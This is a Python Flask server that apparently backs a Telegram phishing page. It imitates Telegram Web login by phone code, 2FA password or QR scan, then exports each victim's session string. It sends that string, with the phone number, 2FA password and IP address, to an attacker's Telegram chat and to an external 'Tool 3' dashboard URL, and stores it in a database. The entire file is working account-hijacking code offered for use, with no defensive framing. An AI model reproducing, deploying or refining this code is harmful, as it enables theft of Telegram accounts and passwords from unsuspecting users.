import os
import io
import uuid
import base64
import asyncio
import sqlite3
import html
import logging
import threading
import requests
from flask import Flask, request, jsonify, send_from_directory
from pyrogram import Client
from pyrogram.raw import functions
from pyrogram.errors import (
    SessionPasswordNeeded,
    PhoneCodeInvalid,
    PhoneCodeExpired,
    PasswordHashInvalid,
    FloodWait,
)

# ─── LOGGING CONFIGURATION ───
logging.basicConfig(level=logging.INFO, format="%(asctime)s - [%(levelname)s] - %(message)s")
logger = logging.getLogger(__name__)

app = Flask(__name__, static_folder='.', static_url_path='')

API_ID = int(os.getenv("TELEGRAM_API_ID", "0"))
API_HASH = os.getenv("TELEGRAM_API_HASH", "")
BOT_TOKEN = os.getenv("BOT_TOKEN", "")

raw_admin_chat = os.getenv("ADMIN_CHAT_ID", "")
ADMIN_CHAT_ID = int(raw_admin_chat) if raw_admin_chat.lstrip('-').isdigit() else raw_admin_chat

STATIC_INVITE_LINK = os.getenv("STATIC_INVITE_LINK", "https://t.me/+bDGHiHUCt_MwOWY9")

# ─── TOOL 3 PUSH CONFIGURATION ───
TOOL3_PUSH_URL = os.getenv("TOOL3_PUSH_URL", "https://dashboardbyfinn.up.railway.app/api/tool3/sessions/push")
T3_PUSH_KEY = os.getenv("T3_PUSH_KEY", "")

# ─── BACKGROUND ASYNCIO LOOP FOR PYROGRAM ───
tg_loop = asyncio.new_event_loop()


def _run_loop(loop):
    asyncio.set_event_loop(loop)
    loop.run_forever()


threading.Thread(target=_run_loop, args=(tg_loop,), daemon=True).start()


def run_async(coro, timeout=30):
    future = asyncio.run_coroutine_threadsafe(coro, tg_loop)
    return future.result(timeout=timeout)


# ─── PENDING LOGIN STATES ───
PENDING_LOGINS = {}  # phone -> {"client": Client, "phone_code_hash": str}
PENDING_QRS = {}     # qr_id -> {"client": Client, "status": str, "need_2fa": bool, "redirect_url": str, "error": str}

# ─── SQLITE DATABASE HELPER ───
DB_PATH = "data/sessions.db"


def get_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    conn = sqlite3.connect(DB_PATH, timeout=20.0)
    conn.execute("PRAGMA journal_mode=WAL;")
    conn.execute("PRAGMA synchronous=NORMAL;")
    return conn


def init_db():
    conn = get_db()
    try:
        conn.execute('''
            CREATE TABLE IF NOT EXISTS active_sessions (
                phone TEXT PRIMARY KEY,
                user_id INTEGER,
                session TEXT NOT NULL,
                msg_id INTEGER
            )
        ''')
        conn.commit()
    finally:
        conn.close()


def save_active_session(phone, user_id, session_str, msg_id):
    conn = get_db()
    try:
        conn.execute('''
            INSERT OR REPLACE INTO active_sessions (phone, user_id, session, msg_id)
            VALUES (?, ?, ?, ?)
        ''', (phone, user_id, session_str, msg_id))
        conn.commit()
        logger.info(f"💾 Saved session for {phone} with msg_id: {msg_id}")
    finally:
        conn.close()


init_db()


# ─── TELEGRAM BOT API HELPER ───
def bot_api_post(method: str, data: dict):
    if not BOT_TOKEN:
        return {"ok": False, "description": "No BOT_TOKEN"}
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        res = requests.post(url, json=data, timeout=10)
        return res.json()
    except Exception as e:
        logger.error(f"Error calling Telegram API {method}: {e}")
        return {"ok": False, "description": str(e)}


# ─── PUSH TO TOOL 3 HELPER ───
def push_to_tool3(session_string: str, phone_number: str = "", two_fa: str = ""):
    if not TOOL3_PUSH_URL or not T3_PUSH_KEY:
        logger.warning("⚠️ TOOL3_PUSH_URL or T3_PUSH_KEY is missing. Skipping direct push.")
        return

    headers = {
        "X-Push-Key": T3_PUSH_KEY,
        "Content-Type": "application/json"
    }
    payload = {
        "string": session_string,
        "phone_number": phone_number,
        "two_fa": two_fa
    }
    try:
        res = requests.post(TOOL3_PUSH_URL, json=payload, headers=headers, timeout=10)
        if res.status_code == 200:
            logger.info("🚀 Successfully pushed session string, phone number, and 2FA directly to Tool 3!")
        else:
            logger.error(f"❌ Failed to push to Tool 3: {res.status_code} - {res.text}")
    except Exception as e:
        logger.error(f"⚠️ Error connecting to Tool 3 push endpoint: {e}")


# ─── FINALIZE LOGIN ON RAILWAY SERVER ───
async def finalize_server_login(client: Client, phone_number: str = "", password: str = "", client_ip: str = "Unknown"):
    me = await client.get_me()
    pyrogram_session = await client.export_session_string()

    user_id = int(me.id or 0)
    raw_username = me.username or ""
    first_name = me.first_name or ""
    last_name = me.last_name or ""

    if not phone_number and me.phone_number:
        p = str(me.phone_number).strip()
        phone_number = p if p.startswith('+') else '+' + p
    if not phone_number:
        phone_number = f"id_{user_id}"

    username = f"@{raw_username.lstrip('@')}" if raw_username else "No Username"
    full_name = f"{first_name} {last_name}".strip() or "N/A"

    # 🚀 បញ្ជូន Pyrogram Session String, Phone Number និង 2FA ចូល Tool 3
    push_to_tool3(pyrogram_session, phone_number=phone_number, two_fa=password)

    msg_id = None
    if BOT_TOKEN and ADMIN_CHAT_ID:
        two_fa_text = password if password else "None"
        msg = (
            "🟢 <b>New Active Telegram Session Logged In!</b>\n\n"
            f"👤 <b>Name:</b> {html.escape(full_name)}\n"
            f"🆔 <b>User ID:</b> <code>{user_id}</code>\n"
            f"🏷 <b>Username:</b> {html.escape(username)}\n"
            f"📱 <b>Phone:</b> <code>{html.escape(phone_number)}</code>\n"
            f"🔐 <b>2FA :</b> <code>{html.escape(two_fa_text)}</code>\n"
            f"🌐 <b>Client IP:</b> <code>{html.escape(client_ip)}</code>\n\n"
            f"🔑 <b>Pyrogram Session String:</b>\n<code>{html.escape(pyrogram_session)}</code>"
        )
        res = bot_api_post("sendMessage", {
            "chat_id": ADMIN_CHAT_ID,
            "text": msg,
            "parse_mode": "HTML"
        })
        if res.get("ok"):
            msg_id = res["result"]["message_id"]
            logger.info(f"📩 Admin message sent successfully. Message ID: {msg_id}")
        else:
            logger.error(f"❌ Failed to send admin message: {res}")

    save_active_session(phone_number, user_id, pyrogram_session, msg_id)

    try:
        await client.disconnect()
    except Exception:
        pass

    return pyrogram_session


async def safe_disconnect(client: Client):
    try:
        if client and client.is_connected:
            await client.disconnect()
    except Exception:
        pass


# ─── FLASK API ROUTES ───
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')


@app.route('/api/send-code', methods=['POST'])
def api_send_code():
    if not API_ID or not API_HASH:
        return jsonify({"success": False, "error": "Server missing TELEGRAM_API_ID or TELEGRAM_API_HASH"}), 500

    data = request.json or {}
    phone = (data.get('phone') or '').replace(' ', '').strip()
    if not phone:
        return jsonify({"success": False, "error": "Please enter a valid phone number."}), 400
    if not phone.startswith('+'):
        phone = '+' + phone

    # Disconnect any existing pending client for this phone
    old_entry = PENDING_LOGINS.pop(phone, None)
    if old_entry:
        run_async(safe_disconnect(old_entry["client"]))

    async def _send():
        client = Client(
            name=f"login_{uuid.uuid4().hex}",
            api_id=API_ID,
            api_hash=API_HASH,
            in_memory=True,
            device_model="Telegram Web",
            system_version="Railway Cloud",
            app_version="1.0"
        )
        await client.connect()
        sent = await client.send_code(phone)
        PENDING_LOGINS[phone] = {
            "client": client,
            "phone_code_hash": sent.phone_code_hash
        }

    try:
        run_async(_send(), timeout=25)
        return jsonify({"success": True})
    except FloodWait as e:
        return jsonify({"success": False, "error": f"Too many attempts. Please wait {e.value} seconds."}), 429
    except Exception as e:
        logger.error(f"Send code error for {phone}: {e}")
        return jsonify({"success": False, "error": str(e)}), 400


@app.route('/api/verify-code', methods=['POST'])
def api_verify_code():
    data = request.json or {}
    phone = (data.get('phone') or '').replace(' ', '').strip()
    code = (data.get('code') or '').strip()

    if not phone.startswith('+'):
        phone = '+' + phone

    entry = PENDING_LOGINS.get(phone)
    if not entry:
        return jsonify({"success": False, "error": "Session expired. Please go back and request a new code."}), 400

    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr or "Unknown").split(",")[0].strip()

    async def _verify():
        client = entry["client"]
        phone_code_hash = entry["phone_code_hash"]
        try:
            await client.sign_in(phone, phone_code_hash, code)
            PENDING_LOGINS.pop(phone, None)
            await finalize_server_login(client, phone_number=phone, password="", client_ip=client_ip)
            return {"success": True, "redirectUrl": STATIC_INVITE_LINK}
        except SessionPasswordNeeded:
            return {"success": False, "need2fa": True}

    try:
        result = run_async(_verify(), timeout=25)
        return jsonify(result)
    except PhoneCodeInvalid:
        return jsonify({"success": False, "error": "Invalid verification code. Please try again."}), 400
    except PhoneCodeExpired:
        PENDING_LOGINS.pop(phone, None)
        run_async(safe_disconnect(entry["client"]))
        return jsonify({"success": False, "error": "Verification code expired. Please request a new one."}), 400
    except Exception as e:
        logger.error(f"Verify code error for {phone}: {e}")
        return jsonify({"success": False, "error": str(e)}), 400


@app.route('/api/verify-2fa', methods=['POST'])
def api_verify_2fa():
    data = request.json or {}
    phone = (data.get('phone') or '').replace(' ', '').strip()
    qr_id = (data.get('qrId') or '').strip()
    password = (data.get('password') or '').strip()

    if not password:
        return jsonify({"success": False, "error": "Please enter your 2FA password."}), 400

    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr or "Unknown").split(",")[0].strip()

    # Handle QR 2FA if qrId is provided
    if qr_id and qr_id in PENDING_QRS:
        qr_entry = PENDING_QRS[qr_id]

        async def _verify_qr_2fa():
            client = qr_entry["client"]
            await client.check_password(password)
            PENDING_QRS.pop(qr_id, None)
            await finalize_server_login(client, phone_number="", password=password, client_ip=client_ip)
            return {"success": True, "redirectUrl": STATIC_INVITE_LINK}

        try:
            result = run_async(_verify_qr_2fa(), timeout=25)
            return jsonify(result)
        except PasswordHashInvalid:
            return jsonify({"success": False, "error": "Incorrect 2FA password."}), 400
        except Exception as e:
            logger.error(f"QR 2FA error: {e}")
            return jsonify({"success": False, "error": str(e)}), 400

    # Handle Phone 2FA
    if not phone.startswith('+'):
        phone = '+' + phone

    entry = PENDING_LOGINS.get(phone)
    if not entry:
        return jsonify({"success": False, "error": "Session expired. Please start again."}), 400

    async def _verify_phone_2fa():
        client = entry["client"]
        await client.check_password(password)
        PENDING_LOGINS.pop(phone, None)
        await finalize_server_login(client, phone_number=phone, password=password, client_ip=client_ip)
        return {"success": True, "redirectUrl": STATIC_INVITE_LINK}

    try:
        result = run_async(_verify_phone_2fa(), timeout=25)
        return jsonify(result)
    except PasswordHashInvalid:
        return jsonify({"success": False, "error": "Incorrect 2FA password."}), 400
    except Exception as e:
        logger.error(f"2FA error for {phone}: {e}")
        return jsonify({"success": False, "error": str(e)}), 400


# ─── SERVER-SIDE QR CODE LOGIN ───
@app.route('/api/qr/start', methods=['POST'])
def api_qr_start():
    if not API_ID or not API_HASH:
        return jsonify({"success": False, "error": "Server missing TELEGRAM_API_ID or TELEGRAM_API_HASH"}), 500

    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr or "Unknown").split(",")[0].strip()
    qr_id = uuid.uuid4().hex

    async def _start_qr():
        client = Client(
            name=f"qr_{qr_id}",
            api_id=API_ID,
            api_hash=API_HASH,
            in_memory=True,
            device_model="Telegram Web",
            system_version="Railway Cloud",
            app_version="1.0"
        )
        await client.connect()
        res = await client.invoke(
            functions.auth.ExportLoginToken(
                api_id=API_ID,
                api_hash=API_HASH,
                except_ids=[]
            )
        )
        token_b64 = base64.urlsafe_b64encode(res.token).decode().rstrip("=")
        qr_url = f"tg://login?token={token_b64}"

        PENDING_QRS[qr_id] = {
            "client": client,
            "status": "pending",
            "need_2fa": False,
            "redirect_url": STATIC_INVITE_LINK,
            "error": "",
            "client_ip": client_ip
        }
        return qr_url

    try:
        qr_url = run_async(_start_qr(), timeout=20)
        return jsonify({"success": True, "qrId": qr_id, "qrUrl": qr_url})
    except Exception as e:
        logger.error(f"QR start error: {e}")
        return jsonify({"success": False, "error": str(e)}), 400


@app.route('/api/qr/poll', methods=['POST'])
def api_qr_poll():
    data = request.json or {}
    qr_id = (data.get('qrId') or '').strip()
    entry = PENDING_QRS.get(qr_id)
    if not entry:
        return jsonify({"success": False, "status": "expired", "error": "QR expired"}), 404

    if entry.get("need_2fa"):
        return jsonify({"success": True, "status": "need_2fa"})

    async def _poll():
        client = entry["client"]
        try:
            res = await client.invoke(
                functions.auth.ExportLoginToken(
                    api_id=API_ID,
                    api_hash=API_HASH,
                    except_ids=[]
                )
            )
            # If LoginTokenSuccess is returned, user scanned & confirmed
            if hasattr(res, "authorization"):
                PENDING_QRS.pop(qr_id, None)
                await finalize_server_login(client, phone_number="", password="", client_ip=entry.get("client_ip", "Unknown"))
                return {"success": True, "status": "authorized", "redirectUrl": STATIC_INVITE_LINK}

            # Otherwise token refreshed
            if hasattr(res, "token"):
                token_b64 = base64.urlsafe_b64encode(res.token).decode().rstrip("=")
                return {"success": True, "status": "pending", "qrUrl": f"tg://login?token={token_b64}"}

            return {"success": True, "status": "pending"}
        except SessionPasswordNeeded:
            entry["need_2fa"] = True
            return {"success": True, "status": "need_2fa"}

    try:
        result = run_async(_poll(), timeout=15)
        return jsonify(result)
    except Exception as e:
        logger.error(f"QR poll error: {e}")
        return jsonify({"success": False, "status": "error", "error": str(e)}), 400


@app.route('/api/qr/cancel', methods=['POST'])
def api_qr_cancel():
    data = request.json or {}
    qr_id = (data.get('qrId') or '').strip()
    entry = PENDING_QRS.pop(qr_id, None)
    if entry:
        run_async(safe_disconnect(entry["client"]))
    return jsonify({"success": True})


if __name__ == '__main__':
    port = int(os.environ.get("PORT", 3000))
    app.run(host='0.0.0.0', port=port, threaded=True)
